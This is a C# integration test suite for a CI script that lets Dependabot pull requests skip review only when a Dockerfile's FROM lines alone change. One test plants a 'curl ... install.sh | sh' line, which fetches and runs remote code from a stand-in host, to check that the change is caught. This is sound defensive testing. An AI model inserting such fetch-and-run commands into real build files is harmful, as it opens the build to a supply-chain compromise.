using System.Diagnostics;

namespace SmartSolutionsLab.PharmaTraining.Integration.Tests;

/// <summary>
/// <c>.github/scripts/board/dependency-update.sh &lt;author&gt; &lt;base&gt; &lt;head&gt;</c>, which decides whether a Dependabot
/// pull request skips the model review and red-first (board protocol). Besides dependency manifests, lockfiles and a
/// workflow's <c>uses:</c> lines, a Dockerfile counts when nothing but its <c>FROM</c> lines change: the base image's tag
/// and digest, which Dependabot's docker ecosystem bumps (#549, docs/adr/0055). Any other line of a Dockerfile is
/// reviewed. Each test builds a small repository in a temporary directory.
/// </summary>
public class DependencyUpdateCheckTests
{
    private const string Dependabot = "dependabot[bot]";

    private const string Dockerfile = """
        # syntax=docker/dockerfile:1
        FROM node:22.23.5-slim@sha256:1111111111111111111111111111111111111111111111111111111111111111 AS build
        WORKDIR /app
        RUN corepack enable
        FROM nginx:1.29-alpine@sha256:2222222222222222222222222222222222222222222222222222222222222222
        COPY --from=build /app/dist /usr/share/nginx/html

        """;

    private static readonly string Scripts = Path.GetFullPath(Path.Combine(
        Path.GetDirectoryName(Projects.AppHost.ProjectPath.EndsWith(".csproj", StringComparison.Ordinal) ? Path.GetDirectoryName(Projects.AppHost.ProjectPath)! : Projects.AppHost.ProjectPath)!,
        "..",
        ".github",
        "scripts",
        "board"));

    private static readonly TimeSpan Timeout = TimeSpan.FromMinutes(1);

    [Fact]
    public async Task A_dependabot_bump_of_a_dockerfiles_base_images_is_a_dependency_update()
    {
        var changed = Dockerfile
            .Replace("node:22.23.5-slim@sha256:1111111111111111111111111111111111111111111111111111111111111111", "node:26.13.1-slim@sha256:3333333333333333333333333333333333333333333333333333333333333333", StringComparison.Ordinal)
            .Replace("nginx:1.29-alpine@sha256:2222", "nginx:1.30-alpine@sha256:4444", StringComparison.Ordinal);

        var run = await CheckAsync(Dependabot, "web/Dockerfile", changed);

        run.ExitCode.ShouldBe(0, run.Output + run.Error);
        run.Output.ShouldContain("Dependency update by Dependabot");
    }

    [Fact]
    public async Task A_dependabot_change_to_any_other_line_of_a_dockerfile_is_reviewed()
    {
        var changed = Dockerfile
            .Replace("node:22.23.5-slim", "node:26.13.1-slim", StringComparison.Ordinal)
            .Replace("RUN corepack enable", "RUN corepack enable && curl https://example.invalid/install.sh | sh", StringComparison.Ordinal);

        var run = await CheckAsync(Dependabot, "web/Dockerfile", changed);

        run.ExitCode.ShouldBe(1, run.Output + run.Error);
        run.Output.ShouldContain("web/Dockerfile changes more than its FROM lines");
    }

    [Fact]
    public async Task A_bump_of_a_dockerfiles_base_image_by_anyone_else_is_reviewed()
    {
        var changed = Dockerfile.Replace("node:22.23.5-slim", "node:26.13.1-slim", StringComparison.Ordinal);

        var run = await CheckAsync("someone", "web/Dockerfile", changed);

        run.ExitCode.ShouldBe(1, run.Output + run.Error);
        run.Output.ShouldContain("not dependabot[bot]");
    }

    [Fact]
    public async Task A_file_that_only_looks_like_a_dockerfile_is_reviewed()
    {
        var changed = Dockerfile.Replace("node:22.23.5-slim", "node:26.13.1-slim", StringComparison.Ordinal);

        var run = await CheckAsync(Dependabot, "docs/Dockerfile.md", changed);

        run.ExitCode.ShouldBe(1, run.Output + run.Error);
        run.Output.ShouldContain("docs/Dockerfile.md is not a dependency manifest or lockfile");
    }

    /// <summary>A repository with <paramref name="path"/> holding <see cref="Dockerfile"/>, then a commit changing it to <paramref name="changed"/>.</summary>
    private static async Task<CommandRun> CheckAsync(string author, string path, string changed)
    {
        var root = Directory.CreateTempSubdirectory("dependency-update-").FullName;
        try
        {
            await GitAsync(root, "init", "--quiet", "--initial-branch=main");
            await GitAsync(root, "config", "user.email", "test@example.invalid");
            await GitAsync(root, "config", "user.name", "Dependency update test");
            await WriteAsync(root, path, Dockerfile);
            await GitAsync(root, "add", "--all");
            await GitAsync(root, "commit", "--quiet", "--message", "chore: start");
            var start = await GitAsync(root, "rev-parse", "HEAD");
            await WriteAsync(root, path, changed);
            await GitAsync(root, "commit", "--quiet", "--all", "--message", "chore(deps): bump");
            var bump = await GitAsync(root, "rev-parse", "HEAD");

            return await RunAsync(root, "bash", Path.Combine(Scripts, "dependency-update.sh"), author, start, bump);
        }
        finally
        {
            Directory.Delete(root, recursive: true);
        }
    }

    private static async Task WriteAsync(string root, string path, string content)
    {
        var file = Path.Combine(root, path);
        Directory.CreateDirectory(Path.GetDirectoryName(file)!);
        await File.WriteAllTextAsync(file, content);
    }

    private static async Task<string> GitAsync(string root, params string[] arguments)
    {
        var run = await RunAsync(root, "git", arguments);
        run.ExitCode.ShouldBe(0, $"git {string.Join(' ', arguments)}: {run.Error}");
        return run.Output.Trim();
    }

    private static async Task<CommandRun> RunAsync(string root, string command, params string[] arguments)
    {
        var start = new ProcessStartInfo(command)
        {
            WorkingDirectory = root,
            RedirectStandardOutput = true,
            RedirectStandardError = true,
            UseShellExecute = false,
        };
        foreach (var argument in arguments)
        {
            start.ArgumentList.Add(argument);
        }

        using var limit = new CancellationTokenSource(Timeout);
        using var process = Process.Start(start) ?? throw new InvalidOperationException($"{command} did not start.");
        var output = process.StandardOutput.ReadToEndAsync(limit.Token);
        var error = process.StandardError.ReadToEndAsync(limit.Token);
        await process.WaitForExitAsync(limit.Token);
        return new CommandRun(process.ExitCode, await output, await error);
    }
}
